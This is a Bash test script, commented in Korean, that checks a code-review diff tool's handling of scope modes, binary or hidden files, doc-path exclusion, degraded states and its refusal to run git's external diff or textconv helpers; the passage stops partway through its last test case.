#!/usr/bin/env bash
# review-diff.sh — 모든 범위 모드의 리뷰 diff 를 한 자리에서 만든다.
# 거르기 전 경로 · diff 와 문서 경로를 뺀 diff, doc_paths.py 의 결정을 파일로 남긴다.
set -u

PLUGIN_DIR="$(cd "$(dirname "$0")/.." && pwd)"
RDIFF="$PLUGIN_DIR/scripts/review-diff.sh"
RR="$PLUGIN_DIR/scripts/resolve-range.sh"

. "$(cd "$(dirname "$0")/../../.." && pwd)/shared/tests/assert.sh"
. "$(cd "$(dirname "$0")" && pwd)/lib/reconstruct-skill.sh"

unset DEVBREW_QUALITY_GATES_DOC_PATHS

ROOT=$(mktemp -d "${TMPDIR:-/tmp}/tmp.XXXXXX") && [ -n "$ROOT" ] && [ -d "$ROOT" ] \
  || { echo "test_review_diff: 임시 폴더를 만들지 못했다" >&2; exit 1; }
trap 'rm -rf "$ROOT"' EXIT
TAB=$(printf '\t')
# review-diff.sh 의 stdout 줄 수(있는 열한 줄 + generated_excluded · generated_flagged · generated_kept ·
# large_files · too_large · batches).
STDOUT_LINES=17
# 이 머신 사용자의 git 설정(전역 · 시스템 · XDG)을 읽지 않는다 — 그 설정이 바꾸는 결과는 케이스마다 픽스처로 준다.
: > "$ROOT/gitconfig-empty"; mkdir -p "$ROOT/xdg-empty"
export GIT_CONFIG_GLOBAL="$ROOT/gitconfig-empty" XDG_CONFIG_HOME="$ROOT/xdg-empty" GIT_CONFIG_NOSYSTEM=1

g() {   # g <repo> <git args…> — 전역 설정에 기대지 않는 커밋
  local r="$1"; shift
  git -C "$r" -c user.email=t@t -c user.name=t -c commit.gpgsign=false "$@"
}

# 픽스처: 레포 A(trunk: c0 README · src/a.py · lib/b.py · docs/x.md) 와 그 클론 R(origin/HEAD = trunk).
# R 은 feature 브랜치에 있다. 전역 A R D C0 을 채운다.
# A · R 은 파일에 한 번 지은 견본(_RD_TPL)을 케이스마다 새 폴더에 복사한 것이다. 견본에는 worktree 를 등록하지
# 않는다 — worktree 메타가 절대 경로를 쥐어 사본이 견본을 가리키게 된다.
_RD_TPL="$ROOT/tpl"
# 견본을 짓지 못하면 모든 케이스가 엉뚱하게 실패한다 — 그 자리에서 한 줄로 알리고 끝낸다.
# clone 의 reflog 가 견본 경로를 적는다 — 사본에 견본 경로가 남지 않게, clone 이 된 뒤에만 지운다.
mkdir -p "$_RD_TPL/A/src" "$_RD_TPL/A/lib" "$_RD_TPL/A/docs" \
  && git init -q -b trunk "$_RD_TPL/A" \
  && echo "# a" > "$_RD_TPL/A/README.md" && echo 'x = 1' > "$_RD_TPL/A/src/a.py" \
  && echo 'y = 1' > "$_RD_TPL/A/lib/b.py" && echo "doc" > "$_RD_TPL/A/docs/x.md" \
  && g "$_RD_TPL/A" add -A && g "$_RD_TPL/A" commit -q -m c0 \
  && _RD_C0=$(git -C "$_RD_TPL/A" rev-parse HEAD) \
  && git clone -q "$_RD_TPL/A" "$_RD_TPL/R" && rm -rf "$_RD_TPL/R/.git/logs" \
  && g "$_RD_TPL/R" checkout -q -b feature \
  || { echo "test_review_diff: 견본 리포를 짓지 못했다" >&2; exit 1; }

tpl_git_state() {   # tpl_git_state <리포> — 로컬 git 설정과 .git/hooks 의 이름 · 내용 체크섬
  git -C "$1" config --list --local
  (cd "$1/.git/hooks" 2>/dev/null && find . ! -type d -exec cksum {} + | LC_ALL=C sort)
}
_RD_GIT_A=$(tpl_git_state "$_RD_TPL/A")
_RD_GIT_R=$(tpl_git_state "$_RD_TPL/R")

# 생성 파일 견본(_RD_GEN_TPL): trunk 의 c0 에 이름 규칙에 맞는 파일(yarn.lock · web/app.min.js · NUL 바이트가 든
# bun.lockb · keep.lock), 속성 파일이 단 파일(out/a.gen.html), 속성 파일이 되돌린 파일(keep.lock), src/a.py ·
# README.md 를 둔다. mkgen 이 _RD_TPL 과 같은 꼴로 복사한다.
_RD_GEN_TPL="$ROOT/gtpl"
mkdir -p "$_RD_GEN_TPL/A/web" "$_RD_GEN_TPL/A/out" "$_RD_GEN_TPL/A/src" \
  && git init -q -b trunk "$_RD_GEN_TPL/A" \
  && echo "# a" > "$_RD_GEN_TPL/A/README.md" && echo 'x = 1' > "$_RD_GEN_TPL/A/src/a.py" \
  && echo 'dep@1' > "$_RD_GEN_TPL/A/yarn.lock" && echo 'var a=1;' > "$_RD_GEN_TPL/A/web/app.min.js" \
  && printf 'b\000u\000n\n' > "$_RD_GEN_TPL/A/bun.lockb" && echo 'k@1' > "$_RD_GEN_TPL/A/keep.lock" \
  && echo '<p>1</p>' > "$_RD_GEN_TPL/A/out/a.gen.html" \
  && printf '*.gen.html linguist-generated\nkeep.lock -linguist-generated\n' > "$_RD_GEN_TPL/A/.gitattributes" \
  && g "$_RD_GEN_TPL/A" add -A && g "$_RD_GEN_TPL/A" commit -q -m g0 \
  && _RD_GEN_C0=$(git -C "$_RD_GEN_TPL/A" rev-parse HEAD) \
  && git clone -q "$_RD_GEN_TPL/A" "$_RD_GEN_TPL/R" && rm -rf "$_RD_GEN_TPL/R/.git/logs" \
  && g "$_RD_GEN_TPL/R" checkout -q -b feature \
  || { echo "test_review_diff: 생성 파일 견본 리포를 짓지 못했다" >&2; exit 1; }

mkfix() { mkfix_from "$_RD_TPL" "$_RD_C0"; }
mkgen() { mkfix_from "$_RD_GEN_TPL" "$_RD_GEN_C0"; }

mkfix_from() {   # mkfix_from <견본> <c0> — 견본을 새 폴더에 복사해 A · R · D · C0 을 채운다
  local d; d=$(mktemp -d "$ROOT/fix.XXXXXX") && [ -n "$d" ] && [ -d "$d" ] \
    || { echo "mkfix: 사본 폴더를 만들지 못했다" >&2; exit 1; }
  A="$d/A"; R="$d/R"; D="$d/out"; C0="$2"
  cp -R "$1/A" "$A" && cp -R "$1/R" "$R" && mkdir -p "$D" \
    || { echo "mkfix: 견본을 복사하지 못했다" >&2; exit 1; }
  git -C "$R" remote set-url origin "$A" \
    || { echo "mkfix: 사본 R 의 origin 을 사본 A 로 바꾸지 못했다" >&2; exit 1; }
  # 복사한 파일은 inode · ctime 이 달라 index stat 이 낡는다 — plumbing 이 추적 파일을 바뀐 것으로 보지 않게 고친다.
  git -C "$R" update-index -q --refresh \
    || { echo "mkfix: 사본 R 의 index stat 을 새로 재지 못했다" >&2; exit 1; }
}

rd() {   # rd <args…> — R 안에서 review-diff 를 돌린다. OUT · RC 를 채운다.
  OUT=$(cd "$R" && bash "$RDIFF" --dir "$D" --iter 1 "$@" 2>"$ROOT/err"); RC=$?
}

rdd() {   # rdd <dir> <args…> — rd 와 같되 출력 폴더(--dir)를 정한다.
  local dir="$1"; shift
  OUT=$(cd "$R" && bash "$RDIFF" --dir "$dir" --iter 1 "$@" 2>"$ROOT/err"); RC=$?
}

assert_line() {   # assert_line <file> <정확한 한 줄> <msg>
  if grep -qxF -- "$2" "$1" 2>/dev/null; then ok "$3"
  else no "$3"; printf '      line:  %s\n      file:  %s\n' "$2" "$1"; fi
}

assert_no_line() {   # assert_no_line <file> <정확한 한 줄> <msg> — 파일은 있어야 한다
  if [ ! -f "$1" ]; then no "$3 (파일 없음: $1)"
  elif grep -qxF -- "$2" "$1"; then no "$3 (줄이 있다: $2)"
  else ok "$3"; fi
}

gen_row() {   # gen_row <kind> <이스케이프한 경로> — review-i1.gen-files 에서 그 kind · 경로의 줄
  K="$1" P="$2" awk -F '\t' '$1 == ENVIRON["K"] && $2 == ENVIRON["P"] { print; exit }' "$D/review-i1.gen-files" 2>/dev/null
}

gen_base() {   # gen_base <메시지> — A 의 작업 트리를 커밋해 기준(trunk)으로 삼고 R 의 feature 를 그 위로 옮긴다
  g "$A" add -A && g "$A" commit -q -m "$1" && git -C "$R" fetch -q origin \
    && g "$R" checkout -q -B feature origin/trunk && C0=$(git -C "$A" rev-parse HEAD) \
    || { echo "gen_base: 기준 커밋을 옮기지 못했다" >&2; exit 1; }
}

stale_line() {   # stale_line <레포> <트리 이름> — 이전 qg 실행이 남긴 worktree 의 이유 줄(절대 경로)
  local p; p="$(cd "$1" && pwd -P)/.claude/$2"
  printf 'review-diff: 이전 qg 실행이 남긴 worktree %s 는 리뷰하지 않았다 — 다른 qg 실행이 쓰고 있지 않으면 git worktree remove --force %s 로 지운 뒤 다시 돌려라' \
    "$p" "$p"
}

case_session_includes_untracked() {
  echo "[session — untracked 포함]"
  mkfix
  echo 'n = 1' > "$R/new.py"
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field mode "$OUT")" session "mode: session"
  assert_eq "$(field base "$OUT")" "$C0" "base = merge-base"
  assert_eq "$(field head "$OUT")" worktree "head = worktree"
  assert_eq "$(field degraded "$OUT")" no "degraded: no"
  assert_eq "$(field files "$OUT")" 2 "files: 2"
  assert_eq "$(field filtered_files "$OUT")" 2 "filtered_files: 2"
  assert_eq "$(printf '%s\n' "$OUT" | wc -l | tr -d ' ')" "$STDOUT_LINES" "stdout ${STDOUT_LINES}줄"
  assert_eq "$(sed 's/:.*//' <<< "$OUT" | tr '\n' ' ')" \
    "mode base head degraded degraded_reason files filtered_files excluded kept_model doc_paths_source self_state generated_excluded generated_flagged generated_kept large_files too_large batches " "키 순서"
  assert_eq "$(field degraded_reason "$OUT")" - "degraded_reason: -"
  assert_eq "$(field self_state "$OUT")" 0 "self_state: 0"
  [ -f "$D/review-i1.self-state" ] && [ ! -s "$D/review-i1.self-state" ] \
    && ok "review-i1.self-state 는 있고 비어 있다" || no "review-i1.self-state 가 없거나 비지 않았다"
  assert_file_grep "$D/review-i1.names" '^new\.py$' "names 에 untracked new.py"
  assert_file_grep "$D/review-i1.names" '^src/a\.py$' "names 에 src/a.py"
  assert_file_grep "$D/review-i1.full.diff" '^\+\+\+ b/new\.py$' "full.diff 에 '+++ b/new.py'"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/new\.py$' "걸러진 diff 에도 new.py"
}

bin_line() {   # bin_line <이스케이프한 이름> — 바이너리로 보여 리뷰하지 않은 경로의 줄
  printf 'review-diff: 바뀐 경로 %s 는 바이너리로 보여(.gitattributes 의 -diff · binary 이거나 NUL 바이트) 리뷰 diff 에 내용이 없어 리뷰하지 않았다' "$1"
}

rd_mode() {   # rd_mode <mode> — 모드마다 인자를 채워 rd 를 부른다(range 는 C0..HEAD, paths 는 src · lib · 최상위 새 파일)
  case "$1" in
    range)
      printf 'start: %s\nend: %s\n' "$C0" "$(git -C "$R" rev-parse HEAD)" > "$D/range-scope.txt"
      rd --mode range --scope-file "$D/range-scope.txt" ;;
    paths) rd --mode paths --globs src lib 'new*' ;;
    *) rd --mode "$1" ;;
  esac
}

# 「Binary files … differ」 한 줄로만 리뷰 diff 에 든 파일은 리뷰한 것으로 세지 않는다 — 이름과 함께
# 리뷰하지 않았다고 알리고 degraded: yes. 원본 바이트는 리뷰 diff 에 넣지 않는다(--text 없음).
case_binary_attr_not_reviewed() {
  echo "[모든 모드 — -diff 속성으로 숨긴 셸 파일은 리뷰한 것으로 세지 않는다]"
  local mode
  for mode in session branch paths range; do
    mkfix
    printf '*.sh -diff\n' > "$R/.gitattributes"
    printf 'echo HIDDEN_ATTR\n' > "$R/src/run.sh"
    printf 'echo HIDDEN_SPACE\n' > "$R/src/sp ace.sh"
    g "$R" add -A; g "$R" commit -q -m hide
    [ "$mode" = session ] && printf 'echo HIDDEN_UNTRACKED\n' > "$R/new.sh"
    rd_mode "$mode"
    assert_eq "$RC" 0 "$mode: rc 0"
    assert_eq "$(field degraded "$OUT")" yes "$mode: degraded: yes"
    assert_line "$ROOT/err" "$(bin_line src/run.sh)" "$mode: src/run.sh 를 리뷰하지 않았다고 이름과 함께 알린다"
    assert_line "$ROOT/err" "$(bin_line 'src/sp\ ace.sh')" "$mode: 공백 든 이름도 이스케이프해 알린다"
    if [ "$mode" = session ]; then
      assert_line "$ROOT/err" "$(bin_line new.sh)" "$mode: untracked new.sh 도 알린다"
      assert_eq "$(grep -c '바이너리로 보여' "$ROOT/err")" 3 "$mode: 알리는 줄은 셋"
    else
      assert_eq "$(grep -c '바이너리로 보여' "$ROOT/err")" 2 "$mode: 알리는 줄은 둘"
    fi
    assert_file_absent "$ROOT/err" '리뷰 diff 에 들지 못해' "$mode: 이름 대조의 다른 줄로 두 번 알리지 않는다"
    assert_file_absent "$D/review-i1.diff" 'HIDDEN_' "$mode: 숨긴 글은 diff 에 없다(그래서 리뷰 안 됨으로 알린다)"
  done
}

case_binary_nul_not_reviewed() {
  echo "[session · branch — NUL 바이트 파일은 리뷰한 것으로 세지 않는다]"
  local mode
  for mode in session branch; do
    mkfix
    printf 'z = 1\000\nHIDDEN_NUL = 1\n' > "$R/lib/nul.py"
    g "$R" add -A; g "$R" commit -q -m nul
    [ "$mode" = session ] && printf 'w = 1\000\nHIDDEN_UNTRACKED_NUL = 1\n' > "$R/new_nul.py"
    rd_mode "$mode"
    assert_eq "$RC" 0 "$mode: rc 0"
    assert_eq "$(field degraded "$OUT")" yes "$mode: degraded: yes"
    assert_line "$ROOT/err" "$(bin_line lib/nul.py)" "$mode: lib/nul.py 를 이름과 함께 알린다"
    [ "$mode" = session ] \
      && assert_line "$ROOT/err" "$(bin_line new_nul.py)" "$mode: untracked new_nul.py 도 알린다"
  done
}

case_binary_png_bytes_not_in_diff() {
  echo "[session — 진짜 PNG 바이트는 리뷰 diff 에 들어가지 않는다]"
  mkfix
  # PNG 머리 + IHDR + UTF-8 이 아닌 바이트
  printf '\211PNG\r\n\032\n\000\000\000\rIHDR\377\376\375\200\201' > "$R/logo.png"
  g "$R" add -A; g "$R" commit -q -m png
  printf '\211PNG\r\n\032\n\000\000\000\rIHDR\377\376\375\200\202' > "$R/new.png"
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  local f
  for f in "$D/review-i1.diff" "$D/review-i1.full.diff"; do
    if python3 -I -c 'import sys; d = open(sys.argv[1], "rb").read(); d.decode("utf-8"); sys.exit(1 if (b"\0" in d or b"IHDR" in d) else 0)' "$f" 2>/dev/null; then
      ok "$(basename "$f") 에 PNG 바이트가 없다(UTF-8 로 읽힌다)"
    else
      no "$(basename "$f") 에 PNG 바이트가 없다(UTF-8 로 읽힌다)"
    fi
  done
  assert_file_grep "$D/review-i1.diff" '^\+x = 2$' "텍스트 파일 글은 그대로 있다"
  assert_eq "$(field degraded "$OUT")" yes "degraded: yes"
  assert_line "$ROOT/err" "$(bin_line logo.png)" "logo.png 를 이름과 함께 알린다"
  assert_line "$ROOT/err" "$(bin_line new.png)" "new.png 를 이름과 함께 알린다"
}

case_binary_deleted_flagged() {
  echo "[range — 바이너리로 보인 파일을 지우면 지운 줄도 가려진다 — 리뷰 안 됨으로 알린다]"
  mkfix
  printf '\211PNG\r\n\032\n\000\000\000\rIHDR\377' > "$R/logo.png"
  g "$R" add -A; g "$R" commit -q -m png
  local start; start=$(git -C "$R" rev-parse HEAD)
  g "$R" rm -q logo.png
  echo 'x = 2' > "$R/src/a.py"
  g "$R" add -A; g "$R" commit -q -m rm-png
  printf 'start: %s\nend: %s\n' "$start" "$(git -C "$R" rev-parse HEAD)" > "$D/range-scope.txt"
  rd --mode range --scope-file "$D/range-scope.txt"
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field degraded "$OUT")" yes "degraded: yes"
  assert_file_grep "$ROOT/err" '바뀐 경로 logo.png 는 바이너리로 보여' "지운 logo.png 를 리뷰 안 됨으로 알린다"
  assert_file_grep "$D/review-i1.diff" '^deleted file mode' "지운 것은 diff 에 보인다"
  # 양성 짝 — 텍스트 파일을 지우면 지운 줄이 diff 에 보여 알리지 않는다
  mkfix
  printf 'gone = 1\n' > "$R/src/old.py"
  g "$R" add -A; g "$R" commit -q -m old
  start=$(git -C "$R" rev-parse HEAD)
  g "$R" rm -q src/old.py
  g "$R" commit -q -m rm-old
  printf 'start: %s\nend: %s\n' "$start" "$(git -C "$R" rev-parse HEAD)" > "$D/range-scope.txt"
  rd --mode range --scope-file "$D/range-scope.txt"
  assert_eq "$(field degraded "$OUT")" no "지운 텍스트 파일: degraded: no"
  assert_file_absent "$ROOT/err" '바이너리로 보여' "지운 텍스트 파일은 알리지 않는다"
  assert_file_grep "$D/review-i1.diff" '^-gone = 1' "지운 텍스트 줄은 diff 에 보인다"
}

case_binary_mode_only_not_degraded() {
  echo "[range — 바이너리 파일의 모드만 바뀌면 diff 에 전부 보인다 — 리뷰 안 됨으로 알리지 않는다]"
  local start
  mkfix
  printf '\211PNG\r\n\032\n\000\000\000\rIHDR\377' > "$R/logo.png"
  g "$R" add -A; g "$R" commit -q -m png
  start=$(git -C "$R" rev-parse HEAD)
  chmod +x "$R/logo.png"
  echo 'x = 3' > "$R/src/a.py"
  g "$R" add -A; g "$R" commit -q -m mode
  printf 'start: %s\nend: %s\n' "$start" "$(git -C "$R" rev-parse HEAD)" > "$D/range-scope.txt"
  rd --mode range --scope-file "$D/range-scope.txt"
  assert_eq "$RC" 0 "rc 0"
  assert_file_grep "$D/review-i1.diff" '^new mode 100755' "모드 바뀜이 diff 에 보인다(전제)"
  assert_eq "$(field degraded "$OUT")" no "degraded: no"
  assert_file_absent "$ROOT/err" '바이너리로 보여' "모드만 바뀐 logo.png 를 알리지 않는다"
}

case_text_only_not_degraded() {
  echo "[session · branch — 텍스트 파일만 바뀌면 degraded 가 아니다]"
  local mode
  for mode in session branch; do
    mkfix
    printf 'echo VISIBLE\n' > "$R/src/run.sh"
    g "$R" add -A; g "$R" commit -q -m text
    [ "$mode" = session ] && printf 'echo VISIBLE_UNTRACKED\n' > "$R/new.sh"
    rd_mode "$mode"
    assert_eq "$RC" 0 "$mode: rc 0"
    assert_eq "$(field degraded "$OUT")" no "$mode: degraded: no"
    assert_file_absent "$ROOT/err" '리뷰하지 않았다' "$mode: 리뷰하지 않았다는 줄이 없다"
    assert_file_grep "$D/review-i1.diff" '^\+echo VISIBLE$' "$mode: 셸 파일 글이 diff 에 있다"
  done
}

case_session_doc_excluded() {
  echo "[session — 문서 경로 제외]"
  mkfix
  echo "# changed" > "$R/README.md"
  echo 'x = 2' > "$R/src/a.py"
  echo "new" > "$R/CHANGELOG.md"   # untracked 문서도 빠진다
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field excluded "$OUT")" 2 "excluded: 2"
  assert_eq "$(field kept_model "$OUT")" 0 "kept_model: 0"
  assert_eq "$(field doc_paths_source "$OUT")" default "doc_paths_source: default"
  assert_eq "$(field files "$OUT")" 3 "files: 3"
  assert_eq "$(field filtered_files "$OUT")" 1 "filtered_files: 1"
  assert_file_absent "$D/review-i1.diff" 'README' "걸러진 diff 에 README 없음"
  assert_file_absent "$D/review-i1.diff" 'CHANGELOG' "걸러진 diff 에 untracked CHANGELOG 없음"
  assert_file_grep "$D/review-i1.full.diff" '^\+\+\+ b/CHANGELOG\.md$' "full.diff 에는 untracked CHANGELOG 가 있다"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/src/a\.py$' "걸러진 diff 에 src/a.py 있음"
  assert_file_grep "$D/review-i1.full.diff" '^\+\+\+ b/README\.md$' "full.diff 에는 README 가 남는다"
  assert_file_grep "$D/review-i1.doc-paths" "^exclude${TAB}README\.md\$" "doc-paths 파일에 'exclude<TAB>README.md'"
  local leftovers; leftovers=$(find "$D" -name '.review-diff*' | wc -l | tr -d ' ')
  assert_eq "$leftovers" 0 "임시 파일이 남지 않는다"
}

case_range_uses_frozen_pair() {
  echo "[range — 얼린 두 커밋]"
  mkfix
  echo 'x = 2' > "$A/src/a.py"; g "$A" commit -q -am c1
  echo "# r" > "$A/README.md"; g "$A" commit -q -am c2
  local end; end=$(git -C "$A" rev-parse HEAD)
  git -C "$R" fetch -q origin
  g "$R" checkout -q --detach "$C0"
  local F="$D/range-scope.txt"
  (cd "$R" && bash "$RR" --out "$F" -- range "$C0" >/dev/null 2>&1)
  assert_eq "$(sed -n 's/^status: //p' "$F")" ok "resolve-range status ok"
  rd --mode range --scope-file "$F"
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field base "$OUT")" "$C0" "base = start"
  assert_eq "$(field head "$OUT")" "$end" "head = end"
  assert_eq "$(field degraded "$OUT")" no "detached HEAD 여도 range 는 degraded 아님"
  assert_eq "$(sort "$D/review-i1.names")" "$(git -C "$R" diff --name-only "$C0" "$end" | sort)" \
    "names = git diff --name-only start end"
  assert_eq "$(field excluded "$OUT")" 1 "README 는 빠진다"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/src/a\.py$' "걸러진 diff 에 src/a.py"
}

case_topic_uses_boundary_tree() {
  echo "[topic — boundary · tree]"
  mkfix
  echo 'y = 2' > "$R/lib/b.py"; g "$R" commit -q -am t1
  local tip tree; tip=$(git -C "$R" rev-parse HEAD); tree=$(git -C "$R" rev-parse "HEAD^{tree}")
  local S="$D/topic-scope.txt"
  printf 'status: ok\nboundary: %s\ntree: %s\n' "$C0" "$tree" > "$S"
  rd --mode topic --scope-file "$S"
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field base "$OUT")" "$C0" "base = boundary"
  assert_eq "$(field head "$OUT")" "$tree" "head = tree"
  assert_eq "$(cat "$D/review-i1.names")" "lib/b.py" "names = lib/b.py"
  printf 'boundary: -\ntree: %s\n' "$tree" > "$S"
  rd --mode topic --scope-file "$S"
  assert_eq "$RC" 2 "boundary 가 '-' 면 rc 2"
}

case_settings_change_falls_back() {
  echo "[설정 변경 — 기본 목록으로]"
  mkfix
  mkdir -p "$R/.claude"
  printf '{"env": {"DEVBREW_QUALITY_GATES_DOC_PATHS": "docs/**"}}\n' > "$R/.claude/settings.json"
  echo "doc2" > "$R/docs/x.md"
  g "$R" add -A; g "$R" commit -q -m settings
  OUT=$(cd "$R" && DEVBREW_QUALITY_GATES_DOC_PATHS='docs/**' bash "$RDIFF" --dir "$D" --iter 1 --mode branch 2>"$ROOT/err"); RC=$?
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field doc_paths_source "$OUT")" default-settings-changed "doc_paths_source: default-settings-changed"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/docs/x\.md$' "docs/x.md 가 diff 에 남는다"
  # 양성 짝 — 설정이 바뀌지 않으면 같은 환경 변수가 docs/x.md 를 뺀다.
  mkfix
  echo "doc2" > "$R/docs/x.md"; g "$R" commit -q -am docs
  OUT=$(cd "$R" && DEVBREW_QUALITY_GATES_DOC_PATHS='docs/**' bash "$RDIFF" --dir "$D" --iter 1 --mode branch 2>"$ROOT/err"); RC=$?
  assert_eq "$(field doc_paths_source "$OUT")" env "설정이 그대로면 doc_paths_source: env"
  assert_eq "$(field excluded "$OUT")" 1 "환경 변수 패턴이 docs/x.md 를 뺀다"
}

case_filtered_empty() {
  echo "[걸러진 diff 가 비면]"
  mkfix
  echo "# changed" > "$R/README.md"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field files "$OUT")" 1 "files: 1"
  assert_eq "$(field filtered_files "$OUT")" 0 "filtered_files: 0"
  [ -f "$D/review-i1.diff" ] && [ ! -s "$D/review-i1.diff" ] \
    && ok "review-i1.diff 크기 0" || no "review-i1.diff 가 없거나 비지 않았다"
}

case_degraded_session() {
  echo "[detached HEAD — degraded]"
  mkfix
  g "$R" checkout -q --detach
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field degraded "$OUT")" yes "degraded: yes"
  assert_eq "$(field degraded_reason "$OUT")" detached "degraded_reason: detached"
  assert_file_absent "$ROOT/err" 'set-head' "detached 에는 기본 브랜치 안내가 없다"
  assert_eq "$(field self_state "$OUT")" - "self_state: -"
  [ -f "$D/review-i1.self-state" ] && ok "degraded 에도 self-state 파일을 쓴다" || no "self-state 파일 없음"
  assert_eq "$(field files "$OUT")" - "files: -"
  assert_eq "$(field filtered_files "$OUT")" - "filtered_files: -"
  [ -f "$D/review-i1.diff" ] && [ ! -s "$D/review-i1.diff" ] \
    && ok "review-i1.diff 는 비어 있다" || no "review-i1.diff 가 없거나 비지 않았다"
}

# review-i<N>.mode 는 쓰지 않는다 — 실행이 끝난 세션 폴더에 그 파일이 없고, stdout 의 mode: 줄은 그대로다(양성 짝).
case_no_mode_file() {
  echo "[review-i<N>.mode 를 쓰지 않는다 · stdout 의 mode: 줄은 그대로]"
  mkfix
  echo 'y = 2' > "$R/lib/b.py"; g "$R" commit -q -am t1
  echo 'x = 2' > "$R/src/a.py"
  local mode
  for mode in session branch paths range; do
    rd_mode "$mode"
    assert_eq "$RC" 0 "$mode: rc 0"
    assert_eq "$(field mode "$OUT")" "$mode" "$mode: stdout 의 mode: 줄은 「${mode}」 그대로"
    [ -f "$D/review-i1.diff" ] && ok "$mode: 이 실행이 review-i1.diff 를 썼다(아래 부재 단언의 폴더가 맞다)" \
      || no "$mode: review-i1.diff 가 없다 — 부재 단언이 엉뚱한 폴더를 본다"
    [ -e "$D/review-i1.mode" ] && no "$mode: review-i1.mode 를 썼다" || ok "$mode: review-i1.mode 가 없다"
  done
}

# origin/HEAD 가 없는 레포 — 기준선 사유와 review-diff: 로 시작하는 고치는 법 한 줄.
case_no_default_branch_session() {
  echo "[origin/HEAD 없음 — no-default-branch]"
  mkfix
  git -C "$R" remote set-head origin -d
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field degraded "$OUT")" yes "degraded: yes"
  assert_eq "$(field degraded_reason "$OUT")" no-default-branch "degraded_reason: no-default-branch"
  assert_eq "$(field files "$OUT")" - "files: -"
  assert_eq "$(printf '%s\n' "$OUT" | wc -l | tr -d ' ')" "$STDOUT_LINES" "stdout ${STDOUT_LINES}줄"
  assert_line "$ROOT/err" "review-diff: 기본 브랜치를 찾지 못해 리뷰 범위를 정하지 못했다 — git remote set-head origin --auto 로 고친다" \
    "stderr 에 review-diff: 로 시작하는 set-head 안내 한 줄"
  # 양의 짝 — set-head 로 고치면 degraded 가 아니고 안내도 없다.
  git -C "$R" remote set-head origin --auto >/dev/null
  rd --mode session
  assert_eq "$(field degraded "$OUT")" no "set-head 뒤 degraded: no"
  assert_file_absent "$ROOT/err" 'set-head' "set-head 뒤 안내 없음"
}

case_paths_mode() {
  echo "[paths — 바뀐 파일 ∩ glob]"
  mkfix
  echo 'x = 2' > "$R/src/a.py"; echo 'y = 2' > "$R/lib/b.py"
  rd --mode paths --globs 'src/*'
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(cat "$D/review-i1.names")" "src/a.py" "names 는 src/a.py 하나"
  assert_eq "$(field head "$OUT")" worktree "head = worktree"
  rd --mode paths
  assert_eq "$RC" 2 "--globs 없는 paths 는 rc 2"
}

case_no_ext_diff() {
  echo "[diff.external 을 부르지 않는다]"
  mkfix
  local marker="$ROOT/ext-marker" ext="$ROOT/ext.sh"
  printf '#!/bin/sh\ntouch "%s"\n' "$marker" > "$ext"; chmod +x "$ext"
  git -C "$R" config diff.external "$ext"
  echo 'x = 2' > "$R/src/a.py"; echo 'n = 1' > "$R/new.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  [ ! -e "$marker" ] && ok "외부 diff 표지 없음" || no "외부 diff 가 실행됐다"
  assert_file_grep "$D/review-i1.full.diff" '^\+\+\+ b/src/a\.py$' "양성 짝 — diff 는 만들어졌다"
}

case_no_textconv() {
  echo "[textconv 를 부르지 않는다]"
  mkfix
  local marker="$ROOT/tc-marker" tc="$ROOT/tc.sh"
  printf '#!/bin/sh\ntouch "%s"\ncat "$1"\n' "$marker" > "$tc"; chmod +x "$tc"
  git -C "$R" config diff.mark.textconv "$tc"
  printf '*.py diff=mark\n' > "$R/.git/info/attributes"
  echo 'x = 2' > "$R/src/a.py"; echo 'n = 1' > "$R/new.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  [ ! -e "$marker" ] && ok "textconv 표지 없음" || no "textconv 가 실행됐다"
  assert_file_grep "$D/review-i1.full.diff" '^\+\+\+ b/new\.py$' "양성 짝 — untracked diff 도 만들어졌다"
}

case_doc_rename() {
  echo "[문서 rename — 두 경로 모두 보고 모두 뺀다]"
  mkfix
  git -C "$R" config diff.renames true
  mkdir -p "$R/notes"; g "$R" mv README.md notes/README.md
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_file_grep "$D/review-i1.names" '^README\.md$' "names 에 옛 경로"
  assert_file_grep "$D/review-i1.names" '^notes/README\.md$' "names 에 새 경로"
  assert_eq "$(field excluded "$OUT")" 2 "excluded: 2"
  assert_file_absent "$D/review-i1.diff" 'README' "걸러진 diff 에 README 쪽 없음"
  assert_eq "$(field filtered_files "$OUT")" 1 "filtered_files: 1"
}

case_literal_pathspecs_env() {
  echo "[GIT_LITERAL_PATHSPECS=1 이 거르기를 끄지 못한다]"
  mkfix
  echo "# changed" > "$R/README.md"; echo 'x = 2' > "$R/src/a.py"
  OUT=$(cd "$R" && GIT_LITERAL_PATHSPECS=1 bash "$RDIFF" --dir "$D" --iter 1 --mode session 2>"$ROOT/err"); RC=$?
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field filtered_files "$OUT")" 1 "filtered_files: 1"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/src/a\.py$' "걸러진 diff 에 src/a.py"
  assert_file_absent "$D/review-i1.diff" 'README' "README 는 빠졌다"
}

case_self_state_not_reviewed() {
  echo "[qg 상태 폴더가 리포 안 · 무시 규칙 없음 — 같은 폴더에 번호를 바꿔 두 번]"
  mkfix
  local S="$R/.claude/quality-gates/sid12345"; mkdir -p "$S"   # setup-qg.sh SID 가드 모양(8자 이상)
  echo 'x = 2' > "$R/src/a.py"
